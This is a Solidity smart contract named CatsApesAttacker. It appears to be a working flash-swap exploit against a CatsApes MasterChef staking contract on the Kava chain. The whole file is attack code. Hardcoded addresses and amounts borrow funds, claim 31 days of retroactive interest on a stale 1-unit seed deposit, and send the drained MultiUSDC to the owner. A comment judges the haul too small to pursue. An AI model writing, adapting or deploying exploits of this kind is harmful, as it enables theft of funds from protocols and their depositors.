// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IMasterChefMin {
    function deposit(uint256 pid, uint256 amount) external;
    function withdraw(uint256 pid, uint256 amount) external;
}

interface IEquilibrePairMin {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

/// CatsApes (Kava) 31-day-seed + atomic flash-swap harvester.
/// Seed 1 micro-USDC now, wait 31 days (harvestInterval), then harvest() atomically
/// flash-borrows A MultiUSDC from the Equilibre USDC/axlUSDC pair, deposits A, harvests
/// 31 days of retroactive interest on A+1, withdraws A+1 and repays the flash swap.
/// NOTE: extracted 95.183183 units are Multichain-bridged USDC (MultiUSDC) worth
/// ~$0.0185/unit on Kava, so realizable value is <$1.5 (verdict NO-GO).
contract CatsApesAttacker {
    address public constant MASTERCHEF = 0x85602B00C9bd973B1Afb66EC140A62480CF812d3;
    address public constant MULTIUSDC = 0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    address public constant EQUILIBRE_PAIR = 0x7a08708E06A118F2B22C9000A990155bdEdC31d1;
    uint256 public constant HARVEST_INTERVAL = 2678400; // 31 days
    uint256 public constant DEPOSIT_A = 14621072657; // A+1 = 14,621,072,658 units => 31-day pending = 95,183,183 units (entire MC balance)
    uint256 public constant FLASH_FEE = 43863218; // ceil(A * 0.3%) as empirically accepted by the pair fork test

    address public owner;
    uint256 public seedTime;
    bool public seeded;
    bool public harvested;
    bool private inCallback;

    event Seeded(address indexed owner, uint256 seedTime);
    event Harvested(address indexed owner, uint256 payout);

    constructor() {
        owner = msg.sender;
        IERC20Min(MULTIUSDC).approve(MASTERCHEF, type(uint256).max);
    }

    /// Pulls 1 micro-USDC from msg.sender and seeds pool 2.
    function seed() external {
        require(!seeded, "already seeded");
        require(IERC20Min(MULTIUSDC).transferFrom(msg.sender, address(this), 1), "seed transfer failed");
        IMasterChefMin(MASTERCHEF).deposit(2, 1);
        seeded = true;
        seedTime = block.timestamp;
        emit Seeded(msg.sender, block.timestamp);
    }

    /// Permissionless keeper (only owner) after 31 days: runs atomic flash-swap exploit and sweeps USDC to owner.
    function harvest() external {
        require(msg.sender == owner, "only owner");
        require(seeded && !harvested, "bad state");
        require(block.timestamp >= seedTime + HARVEST_INTERVAL, "seed not mature");
        require(IERC20Min(MULTIUSDC).balanceOf(EQUILIBRE_PAIR) > DEPOSIT_A, "pair liquidity low");
        require(IERC20Min(MULTIUSDC).balanceOf(MASTERCHEF) > 0, "contract already drained");
        harvested = true;
        IEquilibrePairMin(EQUILIBRE_PAIR).swap(0, DEPOSIT_A, address(this), "0x");
        uint256 payout = IERC20Min(MULTIUSDC).balanceOf(address(this));
        if (payout > 0) IERC20Min(MULTIUSDC).transfer(owner, payout);
        emit Harvested(owner, payout);
    }

    /// Equilibre V2 flash-swap callback (fallback accepts any callback selector).
    fallback() external payable {
        require(msg.sender == EQUILIBRE_PAIR, "only pair");
        require(!inCallback, "reentrant");
        inCallback = true;
        IMasterChefMin(MASTERCHEF).deposit(2, DEPOSIT_A); // stale seed timestamp retained (pending on 1 unit = 0)
        IMasterChefMin(MASTERCHEF).deposit(2, 0); // canHarvest == true -> pays 31d interest on A+1
        IMasterChefMin(MASTERCHEF).withdraw(2, DEPOSIT_A + 1); // return principal + seed
        IERC20Min(MULTIUSDC).transfer(EQUILIBRE_PAIR, DEPOSIT_A + FLASH_FEE); // repay flash swap
        inCallback = false;
    }
}
